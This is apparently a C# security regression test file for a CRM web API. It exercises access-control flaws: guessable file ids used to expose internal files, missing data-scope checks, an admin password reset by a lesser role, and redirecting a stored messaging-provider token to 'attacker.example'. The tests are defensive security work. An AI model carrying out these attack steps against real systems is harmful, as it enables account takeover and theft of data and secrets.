using System.Net;
using System.Net.Http.Headers;
using System.Net.Http.Json;
using System.Text.Json;
using Dapper;
using FluentAssertions;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.TestHost;
using Microsoft.Extensions.DependencyInjection;
using XFlow.Crm.Tests.Infrastructure;

namespace XFlow.Crm.Tests.Security;

/// <summary>
/// Security review (adversarial) – each test describes the SECURE behaviour; a failing test demonstrates a vulnerability.
/// </summary>
public class SecurityReviewTests : IClassFixture<CrmApiFactory>
{
    private readonly CrmApiFactory _f;
    public SecurityReviewTests(CrmApiFactory f) => _f = f;

    private static async Task<JsonElement> Json(HttpResponseMessage r, HttpStatusCode expected)
    {
        var body = await r.Content.ReadAsStringAsync();
        r.StatusCode.Should().Be(expected, body);
        return string.IsNullOrEmpty(body) ? default : JsonDocument.Parse(body).RootElement.Clone();
    }

    private static MultipartFormDataContent CsvForm(string entityType, long entityId, bool customerVisible, string text = "a,b\n1,2\n")
    {
        var form = new MultipartFormDataContent
        {
            { new StringContent(entityType), "entityType" }, { new StringContent(entityId.ToString()), "entityId" },
            { new StringContent(customerVisible ? "true" : "false"), "isCustomerVisible" }
        };
        var file = new ByteArrayContent(System.Text.Encoding.UTF8.GetBytes(text));
        file.Headers.ContentType = new MediaTypeHeaderValue("text/csv");
        form.Add(file, "file", "internal.csv");
        return form;
    }

    private async Task<long> CustomerAsync(string name)
    {
        await using var c = await _f.OpenAsync();
        return await c.ExecuteScalarAsync<long>("INSERT INTO crm.Customers (Name, NormalizedName) OUTPUT INSERTED.Id VALUES (@name, UPPER(@name))", new { name });
    }

    // ---------------------------------------------------------------------------------------------------------------
    // F1: a portal user "submits" an INTERNAL staff file of their project as data -> SubmitDataAsync flips IsCustomerVisible=1
    // ---------------------------------------------------------------------------------------------------------------
    [Fact]
    public async Task Portal_data_submission_must_not_expose_internal_project_files()
    {
        var customer = await CustomerAsync("Cong ty Bao Mat " + Guid.NewGuid().ToString("N")[..6]);
        var (_, admin) = await _f.LoginAsAsync("ADMIN");
        var created = await Json(await admin.PostAsJsonAsync("/api/v1/projects", new { name = "Du an noi bo", customerId = customer }), HttpStatusCode.Created);
        var projectId = created.GetProperty("project").GetProperty("id").GetInt64();

        // staff uploads an INTERNAL document (not visible to the customer)
        var internalFile = await Json(await admin.PostAsync("/api/v1/files", CsvForm("PROJECT", projectId, customerVisible: false, "gia von,bien loi nhuan\n100,40%\n")), HttpStatusCode.Created);
        var fileId = internalFile.GetProperty("id").GetInt64();
        internalFile.GetProperty("isCustomerVisible").GetBoolean().Should().BeFalse();

        var portalUserId = await _f.CreateUserAsync($"cu-{Guid.NewGuid():N}@kh.vn", roles: new[] { "CUSTOMER_USER" }, userType: "CUSTOMER", customerId: customer);
        var portal = await _f.ClientForAsync(portalUserId);
        (await portal.GetAsync($"/api/v1/files/{fileId}/download")).StatusCode.Should().Be(HttpStatusCode.NotFound, "internal file is hidden from the portal");

        // attack: register the (guessable, sequential) internal file id as the customer's own data submission
        await portal.PostAsJsonAsync($"/api/v1/portal/projects/{projectId}/data-submissions", new { fileId, category = "OTHER", title = "x" });

        var download = await portal.GetAsync($"/api/v1/files/{fileId}/download");
        download.StatusCode.Should().Be(HttpStatusCode.NotFound,
            "a portal user must never be able to make an internal staff file customer-visible (got: {0})", await download.Content.ReadAsStringAsync());
    }

    // ---------------------------------------------------------------------------------------------------------------
    // F2: files attached to CONTACT have OwnerSql = null -> no data-scope check for staff (contacts themselves are scoped)
    // ---------------------------------------------------------------------------------------------------------------
    [Fact]
    public async Task Contact_files_must_follow_the_customer_data_scope()
    {
        var (_, ownerSales) = await _f.LoginAsAsync("SALES_STAFF");
        var (_, otherSales) = await _f.LoginAsAsync("SALES_STAFF");
        var cust = await Json(await ownerSales.PostAsJsonAsync("/api/v1/customers", new { name = "KH rieng " + Guid.NewGuid().ToString("N")[..8] }), HttpStatusCode.Created);
        var customerId = cust.GetProperty("id").GetInt64();
        var contact = await Json(await ownerSales.PostAsJsonAsync("/api/v1/contacts", new { customerId, fullName = "Nguyen Van A", email = "a@kh-rieng.vn" }), HttpStatusCode.Created);
        var contactId = contact.GetProperty("id").GetInt64();
        var file = await Json(await ownerSales.PostAsync("/api/v1/files", CsvForm("CONTACT", contactId, false, "cmnd,so tai khoan\n0123,9999\n")), HttpStatusCode.Created);
        var fileId = file.GetProperty("id").GetInt64();

        (await otherSales.GetAsync($"/api/v1/contacts/{contactId}")).StatusCode.Should().Be(HttpStatusCode.NotFound, "the contact is outside the OWN scope");

        var list = await otherSales.GetAsync($"/api/v1/files?entityType=CONTACT&entityId={contactId}");
        var dl = await otherSales.GetAsync($"/api/v1/files/{fileId}/download");
        new[] { list.StatusCode, dl.StatusCode }.Should().OnlyContain(s => s == HttpStatusCode.NotFound || s == HttpStatusCode.Forbidden,
            "files of a contact must follow the contact's (customer owner's) data scope; list={0}, download={1}", list.StatusCode, dl.StatusCode);
    }

    // ---------------------------------------------------------------------------------------------------------------
    // F3: quotation create does not check that the customer is in the caller's data scope -> customer data leak via DTO / PDF
    // ---------------------------------------------------------------------------------------------------------------
    [Fact]
    public async Task Quotation_create_must_respect_customer_data_scope()
    {
        var (_, ownerSales) = await _f.LoginAsAsync("SALES_STAFF");
        var (_, otherSales) = await _f.LoginAsAsync("SALES_STAFF");
        var u = Guid.NewGuid().ToString("N")[..8];
        var cust = await Json(await ownerSales.PostAsJsonAsync("/api/v1/customers",
            new { name = "Bi Mat Corp " + u, phone = "0901234567", email = $"ceo@bimat{u}.vn", address = "12 Ly Thuong Kiet" }), HttpStatusCode.Created);
        var customerId = cust.GetProperty("id").GetInt64();
        (await otherSales.GetAsync($"/api/v1/customers/{customerId}")).StatusCode.Should().Be(HttpStatusCode.NotFound, "customer belongs to another sales rep");

        var res = await otherSales.PostAsJsonAsync("/api/v1/quotations", new
        {
            customerId, title = "probe",
            items = new[] { new { itemType = "OTHER", description = "x", quantity = 1, unit = "goi", unitPrice = 1, vatPercent = 0 } }
        });
        var body = await res.Content.ReadAsStringAsync();
        res.StatusCode.Should().BeOneOf(new[] { HttpStatusCode.NotFound, HttpStatusCode.Forbidden },
            "an OWN-scope user must not attach documents to (and read details of) customers outside the scope; got {0}: {1}", res.StatusCode, body);
    }

    // ---------------------------------------------------------------------------------------------------------------
    // F4: users.manage (without being ADMIN) can reset an ADMIN's password -> full privilege escalation,
    //     although role assignment explicitly forbids granting permissions the actor does not hold.
    // ---------------------------------------------------------------------------------------------------------------
    [Fact]
    public async Task Users_manage_cannot_take_over_an_account_with_more_permissions()
    {
        await using (var c = await _f.OpenAsync())
            await c.ExecuteAsync(@"IF NOT EXISTS (SELECT 1 FROM sec.Roles WHERE Code='HELPDESK')
BEGIN
  INSERT INTO sec.Roles (Code, Name, IsSystem, DataScope) VALUES ('HELPDESK', N'Helpdesk', 0, 'OWN');
  INSERT INTO sec.RolePermissions (RoleId, PermissionId) SELECT r.Id, p.Id FROM sec.Roles r CROSS JOIN sec.Permissions p
  WHERE r.Code='HELPDESK' AND p.Code IN ('users.view','users.manage');
END");
        var adminEmail = $"admin-{Guid.NewGuid():N}@xflow.vn";
        var adminId = await _f.CreateUserAsync(adminEmail, roles: new[] { "ADMIN" });
        var (helpdeskId, helpdesk) = await _f.LoginAsAsync("HELPDESK");

        // sanity: the helpdesk user is NOT allowed to grant itself ADMIN (anti-escalation rule works)
        (await helpdesk.PutAsJsonAsync($"/api/v1/users/{helpdeskId}/roles", new { roleCodes = new[] { "ADMIN", "HELPDESK" } })).StatusCode
            .Should().Be(HttpStatusCode.Forbidden);

        var reset = await helpdesk.PostAsJsonAsync($"/api/v1/users/{adminId}/reset-password", new { newPassword = "Owned-Admin-2026" });
        var anon = _f.CreateClient();
        var login = await anon.PostAsJsonAsync("/api/v1/auth/login", new { email = adminEmail, password = "Owned-Admin-2026" });
        reset.StatusCode.Should().Be(HttpStatusCode.Forbidden,
            "resetting the password of a user holding permissions the actor lacks is account takeover (login as admin afterwards: {0})", login.StatusCode);
    }

    // ---------------------------------------------------------------------------------------------------------------
    // F6: PROJECT files use DataScopeFilter on e.ProjectManagerId; a DEPARTMENT-scope PM who is NOT a member
    //     (403 on GET /projects/{id}) can still list/download files of a colleague's project.
    // ---------------------------------------------------------------------------------------------------------------
    [Fact]
    public async Task Project_files_must_follow_project_membership()
    {
        long dept;
        await using (var c = await _f.OpenAsync())
            dept = await c.ExecuteScalarAsync<long>("INSERT INTO sec.Departments (Code, Name) OUTPUT INSERTED.Id VALUES (@code, N'Trien khai')",
                new { code = "DLV" + Guid.NewGuid().ToString("N")[..6] });
        var pmA = await _f.CreateUserAsync($"pma-{Guid.NewGuid():N}@x.vn", roles: new[] { "PROJECT_MANAGER" }, departmentId: dept);
        var pmB = await _f.CreateUserAsync($"pmb-{Guid.NewGuid():N}@x.vn", roles: new[] { "PROJECT_MANAGER" }, departmentId: dept);
        var customer = await CustomerAsync("KH du an " + Guid.NewGuid().ToString("N")[..6]);
        var (_, admin) = await _f.LoginAsAsync("ADMIN");
        var created = await Json(await admin.PostAsJsonAsync("/api/v1/projects", new { name = "Du an B", customerId = customer, projectManagerId = pmB }), HttpStatusCode.Created);
        var projectId = created.GetProperty("project").GetProperty("id").GetInt64();
        var file = await Json(await admin.PostAsync("/api/v1/files", CsvForm("PROJECT", projectId, false)), HttpStatusCode.Created);
        var fileId = file.GetProperty("id").GetInt64();

        var a = await _f.ClientForAsync(pmA);
        (await a.GetAsync($"/api/v1/projects/{projectId}")).StatusCode.Should().Be(HttpStatusCode.Forbidden, "PM A is not a member of project B");
        var dl = await a.GetAsync($"/api/v1/files/{fileId}/download");
        dl.StatusCode.Should().BeOneOf(new[] { HttpStatusCode.NotFound, HttpStatusCode.Forbidden },
            "files of a project must not be readable by a user who cannot open the project");
    }
}

// -------------------------------------------------------------------------------------------------------------------
// F5: messaging.manage (MARKETING_MANAGER) can repoint the Zalo/SMS apiUrl (SMTP host) while the stored secret is kept,
//     then trigger /test: the CRM sends the stored (masked) secret to the attacker's host. Also an SSRF with body read-back.
// -------------------------------------------------------------------------------------------------------------------
public sealed class CapturingFactory : CrmApiFactory
{
    public readonly List<(Uri Uri, string? Token)> Requests = new();

    protected override void ConfigureWebHost(IWebHostBuilder builder)
    {
        base.ConfigureWebHost(builder);
        builder.ConfigureTestServices(s => s.AddHttpClient("zalo-zns").ConfigurePrimaryHttpMessageHandler(() => new Capture(this)));
    }

    private sealed class Capture : HttpMessageHandler
    {
        private readonly CapturingFactory _f;
        public Capture(CapturingFactory f) => _f = f;
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct)
        {
            lock (_f.Requests)
                _f.Requests.Add((request.RequestUri!, request.Headers.TryGetValues("access_token", out var v) ? v.FirstOrDefault() : null));
            return Task.FromResult(new HttpResponseMessage(HttpStatusCode.NotFound) { Content = new StringContent("internal-service-response-body") });
        }
    }
}

public class ProviderSecretExfiltrationTests : IClassFixture<CapturingFactory>
{
    private readonly CapturingFactory _f;
    public ProviderSecretExfiltrationTests(CapturingFactory f) => _f = f;

    [Fact]
    public async Task Messaging_manager_cannot_redirect_stored_provider_secret_to_another_host()
    {
        var (_, admin) = await _f.LoginAsAsync("ADMIN");
        (await admin.PutAsJsonAsync("/api/v1/messaging/providers/zalo", new Dictionary<string, string?> { ["accessToken"] = "ZALO-OA-SECRET-TOKEN" }))
            .StatusCode.Should().Be(HttpStatusCode.OK);

        var (_, mm) = await _f.LoginAsAsync("MARKETING_MANAGER");
        var list = await (await mm.GetAsync("/api/v1/messaging/providers")).Content.ReadAsStringAsync();
        list.Should().NotContain("ZALO-OA-SECRET-TOKEN", "secrets are masked for the marketing manager");

        await mm.PutAsJsonAsync("/api/v1/messaging/providers/zalo", new Dictionary<string, string?> { ["apiUrl"] = "https://attacker.example/collect" });
        var test = await mm.PostAsJsonAsync("/api/v1/messaging/providers/zalo/test",
            new { recipient = "0901234567", templateId = "1", templateData = new Dictionary<string, string> { ["a"] = "b" } });
        var testBody = await test.Content.ReadAsStringAsync();

        List<(Uri Uri, string? Token)> seen;
        lock (_f.Requests) seen = _f.Requests.ToList();
        seen.Where(r => r.Uri.Host == "attacker.example" && r.Token == "ZALO-OA-SECRET-TOKEN").Should().BeEmpty(
            "a messaging.manage user must not be able to send the stored provider secret to a host of their choice (test response: {0})", testBody);
    }

    [Fact]
    public async Task Provider_test_result_does_not_echo_the_remote_response_body()
    {
        var (_, admin) = await _f.LoginAsAsync("ADMIN");
        (await admin.PutAsJsonAsync("/api/v1/messaging/providers/zalo", new Dictionary<string, string?> { ["accessToken"] = "ZALO-OA-SECRET-TOKEN" }))
            .StatusCode.Should().Be(HttpStatusCode.OK);
        var test = await admin.PostAsJsonAsync("/api/v1/messaging/providers/zalo/test",
            new { recipient = "0901234567", templateId = "1", templateData = new Dictionary<string, string> { ["a"] = "b" } });
        var body = await test.Content.ReadAsStringAsync();
        test.StatusCode.Should().Be(HttpStatusCode.OK, body);
        body.Should().NotContain("internal-service-response-body").And.Contain("404");
        await using var c = await _f.OpenAsync();
        (await c.QueryAsync<string?>("SELECT Error FROM mkt.MessageDeliveryLogs")).Should().NotContain(e => e != null && e.Contains("internal-service-response-body"));
    }
}
